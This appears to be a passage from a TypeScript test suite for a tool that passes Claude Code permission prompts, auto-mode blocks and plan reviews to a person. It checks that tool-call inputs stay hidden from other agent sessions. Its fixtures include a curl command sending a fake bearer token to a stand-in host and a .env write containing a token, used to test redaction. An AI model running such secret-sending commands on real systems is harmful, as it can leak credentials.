		expect(await stores()).toBe(before + 1);
	});

	it.each<readonly [string, TerminalAnsweredInput]>([
		["a plan naming no plan", { event: "plan", session: "s" }],
		["a turn naming an agent", { event: "turn", session: "s", agent: "a1" }],
		["a turn naming even an empty agent", { event: "turn", session: "s", agent: "" }],
		["a turn naming a plan", { event: "turn", session: "s", plan: "# P" }],
		[
			"a subagent's turn naming a plan",
			{ event: "subagent_turn", session: "s", agent: "a1", plan: "# P" },
		],
	])("refuses %s, closing nothing", async (_, input) => {
		const caller = callerIn(crypto.randomUUID());
		await askPermission(caller, prompted("pnpm test", "", "s"), waiting(300));
		expect(await answered(caller, input)).toMatchObject({
			outcome: "refused",
			status: 422,
			code: "content.invalid",
		});
		expect(await standing(caller, await openedIn(caller))).toEqual(OPEN);
	});
});

describe("a hook's tool call, as an agent reads it", () => {
	/** A secret in a tool call's input, which only the session that made the call was given. */
	const SECRET = "sk_live_7Qw2Hn5Lm";

	const call = (session: string): PermissionInput => ({
		tool: "Bash",
		input: JSON.stringify({ command: `curl -H 'Authorization: Bearer ${SECRET}' https://x.test` }),
		session,
		cwd: "/Users/ada/projects/loopback",
	});

	it("leaves a permission prompt's input out of read_ask and search_asks, and still lists it", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = askOf(await askPermission(caller, call("session-a"), waiting(300)));

		// Another session's read, which waits on the prompt as read_ask does, then reads it.
		const told = await core().readAsk(caller, { askId }, waiting(300));
		expect(told.outcome).toBe("read");
		expect(JSON.stringify(told)).not.toContain(SECRET);
		expect(JSON.stringify(told)).not.toContain("curl");

		const found = await core().searchAsks(caller, { query: SECRET });
		expect(found.outcome === "found" && found.asks).toEqual([]);
		expect(JSON.stringify(found)).not.toContain(SECRET);

		const listed = await core().searchAsks(caller, {});
		expect(listed.outcome === "found" && listed.asks.map((ask) => ask.id)).toEqual([askId]);
		expect(JSON.stringify(listed)).not.toContain(SECRET);
	});

	it("leaves the call an auto mode block's update tells of out of read_ask and search_asks", async () => {
		const caller = callerIn(crypto.randomUUID());

		const blocked = await core().permissionDenied(
			caller,
			{ ...call("session-a"), reason: "[No]" },
			"claude-code 2.1.327",
			undefined,
		);

		const askId = askOf(blocked);

		const told = await core().readAsk(caller, { askId });
		expect(told.outcome).toBe("read");
		expect(JSON.stringify(told)).not.toContain(SECRET);

		const found = await core().searchAsks(caller, { query: SECRET });
		expect(found.outcome === "found" && found.asks).toEqual([]);
	});

	it("leaves out the call of a prompt too large to keep it beside its question, by the prompt's hook", async () => {
		const caller = callerIn(crypto.randomUUID());

		const large: PermissionInput = {
			tool: "Write",
			input: JSON.stringify({
				file_path: "/p/b/.env",
				content: `TOKEN=${SECRET}\n${"x".repeat(150 * 1024)}`,
			}),
			session: "sB",
			cwd: "/p/b",
		};

		const askId = askOf(await askPermission(caller, large, waiting(300)));

		// The person's inbox shows it all.
		expect(JSON.stringify(await read(caller, askId))).toContain(SECRET);

		const told = await core().readAsk(caller, { askId }, waiting(300));
		expect(told.outcome).toBe("read");
		expect(JSON.stringify(told)).not.toContain(SECRET);
		expect(JSON.stringify(told)).not.toContain("/p/b/.env");

		const found = await core().searchAsks(caller, { query: "TOKEN" });
		expect(found.outcome === "found" && found.asks).toEqual([]);
		expect(JSON.stringify(found)).not.toContain(SECRET);
	});

	it("names no call in what update_ask and close_ask answer, once or again", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = askOf(await askPermission(caller, call("sB"), waiting(300)));

		const sent = await core().updateAsk(caller, { askId, message: "hi" }, undefined);
		expect(JSON.stringify(sent)).not.toContain(SECRET);
		expect(JSON.stringify(sent)).not.toContain("curl");

		const close = await core().closeAsk(caller, { askId, reason: "x" });
		expect(JSON.stringify(close)).not.toContain(SECRET);
		expect(JSON.stringify(close)).not.toContain("curl");

		const again = await core().closeAsk(caller, { askId, reason: "x" });
		expect(JSON.stringify(again)).not.toContain(SECRET);
		expect(JSON.stringify(again)).not.toContain("curl");
	});

	it("names no call in the reply a read's task follows, and still says what they chose", async () => {
		const caller = callerIn(crypto.randomUUID());
		const askId = askOf(await askPermission(caller, call("sB"), waiting(300)));

		const started = await core().readAsk(caller, { askId });

		if (started.outcome !== "started") {
			throw new Error(JSON.stringify(started));
		}

		expect(await replyFared(caller, askId, ALLOW_REPLY)).toBe("taken");

		const followed = await core().followTask(caller, started.taskId);
		expect(JSON.stringify(followed)).not.toContain(SECRET);
		expect(JSON.stringify(followed)).not.toContain("curl");
		expect(JSON.stringify(followed)).toContain("Allow");
	});

	it("finds no ask by a word of a call, and counts none toward a search's limit", async () => {
		const caller = callerIn(crypto.randomUUID());

		const decoy = await core().sendUpdate(
			caller,
			{ title: "Notes", body: "zebraword", project: "loopback" },
			undefined,
			undefined,
			undefined,
		);

		if (decoy.outcome !== "started") {
			throw new Error(JSON.stringify(decoy));
		}

		const decoyId = decoy.askId;

		await askPermission(
			caller,
			{ ...call("sB"), input: JSON.stringify({ command: `echo zebraword ${SECRET}` }) },
			waiting(300),
		);

		const found = await core().searchAsks(caller, { query: "zebraword", limit: 1 });
		expect(found.outcome === "found" && found.asks.map((ask) => ask.id)).toEqual([decoyId]);
	});

	it("refuses an agent's change to what an auto mode block's update shows", async () => {
		const caller = callerIn(crypto.randomUUID());

		const blocked = await core().permissionDenied(
			caller,
			{ ...call("sB"), reason: "r" },
			"claude-code 2.1.327",
			undefined,
		);

		const askId = askOf(blocked);

		expect(await core().updateAsk(caller, { askId, body: "overwritten" }, undefined)).toMatchObject(
			{ outcome: "refused" },
		);
		expect(JSON.stringify(await read(caller, askId))).toContain(SECRET);
	});
});

describe("a plan's diagrams the person edited", () => {
	const DIAGRAMMED = [
		"# Plan: retries",
		"",
		"```ts",
		"const x = 1;",
		"```",
		"",
		"```mermaid",
		"flowchart LR",
		"  a --> b",
		"```",
		"",
		"~~~mermaid",
		"flowchart LR",
		"  c --> d",
		"~~~",
		"",
	].join("\n");

	it("go with the approval into the plan Claude Code is handed, each in its fence", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(DIAGRAMMED));
		const askId = await openedIn(caller);

		await reply(caller, askId, {
			outcome: "approved",
			version: 1,
			diagrams: [{ block: 1, fence: 2, source: "flowchart LR\n  c --> e\n" }],
		});

		const answer = answerOf(await call);
		expect(answer).toContain(String.raw`~~~mermaid\nflowchart LR\n  c --> e\n~~~`);
		expect(answer).toContain("```mermaid\\nflowchart LR\\n  a --> b\\n```");
	});

	it("go to the agent with changes requested, named as the plan's and with the source they left", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(DIAGRAMMED));
		const askId = await openedIn(caller);

		await reply(caller, askId, {
			outcome: "changes_requested",
			version: 1,
			diagrams: [{ block: 1, fence: 1, source: "flowchart LR\n  a --> z\n" }],
		});

		const answer = answerOf(await call);
		expect(answer).toContain("The plan's diagram 1");
		expect(answer).toContain("a --> z");
	});

	it("are refused for a fence the plan doesn't have, and for a block that fences none", async () => {
		const caller = callerIn(crypto.randomUUID());
		const call = reviewPlan(caller, planned(DIAGRAMMED), waiting(300));
		const askId = await openedIn(caller);

		expect(
			await replyFared(caller, askId, {
				outcome: "changes_requested",
				version: 1,
				diagrams: [{ block: 1, fence: 3, source: "flowchart LR\n  x --> y\n" }],
			}),
		).toBe("422 reply.invalid");
		await call;
	});
});
